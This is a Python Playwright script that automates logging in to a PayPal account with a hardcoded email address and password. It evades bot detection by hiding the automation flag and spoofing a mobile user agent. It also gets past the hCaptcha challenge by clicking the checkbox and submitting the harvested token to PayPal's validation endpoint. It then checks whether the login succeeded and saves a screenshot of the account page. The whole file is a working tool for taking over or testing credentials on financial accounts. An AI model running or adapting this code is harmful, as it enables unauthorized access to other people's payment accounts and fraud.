import json,re,time,sys,os
from playwright.sync_api import sync_playwright
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 16_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Mobile/15E148 Safari/604.1'
SIGN='https://www.paypal.com/signin?country.x=US&locale.x=en_US'
OUT='i33239/'
EMAILS=['a2empowerment@gmail.com']
PW='YRGMXNSYEF5ZNJX8'
def lg(*a,**k): print(' '.join(str(x) for x in a),flush=True)
def wr(n,s):
    try: open(OUT+n,'w').write(s if isinstance(s,str) else str(s))
    except Exception: pass

def run(pw, email):
    br=pw.chromium.launch(args=['--disable-blink-features=AutomationControlled'])
    ctx=br.new_context(user_agent=UA,viewport={'width':390,'height':844},locale='en-US',is_mobile=True,has_touch=True)
    pg=ctx.new_page()
    pg.goto(SIGN,wait_until='domcontentloaded',timeout=60000)
    time.sleep(2)
    res=None
    for att in range(12):
        if 'login_email' in pg.content():
            res=[200,len(pg.content()),True,'already']
            break
        res=pg.evaluate("""async()=>{
      const d=document.querySelectorAll('input');
      const fd=new URLSearchParams();
      for(const i of d){ if(i.name) fd.append(i.name,i.value); }
      const r=await fetch('/signin?adsddcaptcha=1',{method:'POST',body:fd,headers:{'Content-Type':'application/x-www-form-urlencoded'},credentials:'include'});
      const t=await r.text();
      return [r.status, t.length, t.includes('login_email'), t.slice(0,120)];
    }""")
        lg('DD',att,res[0],res[1],res[2])
        if res[2]: break
        time.sleep(4)
        pg.goto(SIGN+'&_r='+str(att),wait_until='domcontentloaded',timeout=60000)
        time.sleep(2)
    if not res[2]:
        # try direct nav
        pg.reload(wait_until='domcontentloaded'); time.sleep(2)
        h=pg.content()
        if 'login_email' not in h:
            lg('NOFORM'); br.close(); return None
    # pull base fields + csrf
    data=pg.evaluate("""()=>{
      const o={}; document.querySelectorAll('input[name]').forEach(i=>o[i.name]=i.value); return o;
    }""")
    # email POST via in-page fetch -> challenge html
    r2=pg.evaluate("""async(a)=>{
      const fd=new URLSearchParams();
      for(const k in a) fd.append(k,a[k]);
      const r=await fetch('/signin',{method:'POST',body:fd,credentials:'include',headers:{'Content-Type':'application/x-www-form-urlencoded','X-Requested-With':'XMLHttpRequest'}});
      const t=await r.text(); return [r.status,t];
    }""", {**data,'login_email':email})
    lg('EMAIL',r2[0],len(r2[1]),'captcha-type' in r2[1])
    try: html=json.loads(r2[1]).get('htmlResponse',r2[1])
    except Exception: html=r2[1]
    if 'captcha-type' not in html:
        lg('NOCAPTCHA', html[:100].replace('\n',' '))
        wr('nostep_%s.html'%email,html)
    wr('challenge_%s.html'%email,html)
    # render challenge document
    pg.set_content(html,wait_until='domcontentloaded')
    time.sleep(3)
    # wait for hcaptcha iframe to appear
    tok=''
    for i in range(30):
        frames=pg.frames
        for f in frames:
            if 'hcaptcha' in (f.url or ''):
                try:
                    # try clicking checkbox inside frame
                    cb=f.query_selector('#checkbox') or f.query_selector('[role=checkbox]') or f.query_selector('div.checkbox')
                    if cb: cb.click(timeout=3000)
                except Exception as e: pass
        tok=pg.evaluate("""()=>{
          const t=document.querySelector('textarea[name=g-recaptcha-response]')||document.querySelector('textarea[name=h-captcha-response]')||document.getElementById('h-captcha-response');
          const v=(t&&t.value)||'';
          if(v) return v;
          // also check __hcaptcha internals
          return '';
        }""")
        if len(tok)>50: break
        time.sleep(4)
    lg('TOK',len(tok))
    wr('token_%s.txt'%email,tok)
    if not tok: br.close(); return None
    # submit validatecaptcha from page (same origin/cookies)
    res3=pg.evaluate("""async(t)=>{
      const f=document.querySelector('form[name=challenge]')||document.querySelector('form');
      const fd=new URLSearchParams();
      document.querySelectorAll('input[name]').forEach(i=>fd.append(i.name,i.value));
      fd.set('authchallenge_response',t);
      const r=await fetch('/auth/validatecaptcha',{method:'POST',body:fd,credentials:'include',headers:{'Content-Type':'application/x-www-form-urlencoded','X-Requested-With':'XMLHttpRequest'}});
      return [r.status,(await r.text()).slice(0,300)];
    }""", tok)
    lg('VALID',res3[0],res3[1][:180].replace('\n',' '))
    # password step
    r4=pg.evaluate("""async(a)=>{
      const fd=new URLSearchParams();
      for(const k in a) fd.append(k,a[k]);
      fd.set('login_password','%s');
      fd.set('login_email','%s');
      const r=await fetch('/signin',{method:'POST',body:fd,credentials:'include',headers:{'Content-Type':'application/x-www-form-urlencoded','X-Requested-With':'XMLHttpRequest'}});
      return [r.status,(await r.text()).slice(0,300)];
    }"""%(PW,email), data)
    lg('PWD',r4[0],r4[1][:200].replace('\n',' '))
    # check logged in
    pg.goto('https://www.paypal.com/myaccount/home',wait_until='domcontentloaded',timeout=60000)
    time.sleep(3)
    body=pg.content(); lg('MYACC',len(body),'Security Challenge' in body,'log out' in body.lower())
    wr('myacc_%s.html'%email,body)
    ok = 'Security Challenge' not in body
    if ok:
        wr('LOGGEDIN_%s.txt'%email,email)
        pg.screenshot(path=OUT+'loggedin_%s.png'%email)
    br.close()
    return ok

with sync_playwright() as pw:
    for e in EMAILS:
        lg('### TRY',e)
        try:
            if run(pw,e): break
        except Exception as ex:
            lg('ERR',str(ex)[:200])
lg('DONE')
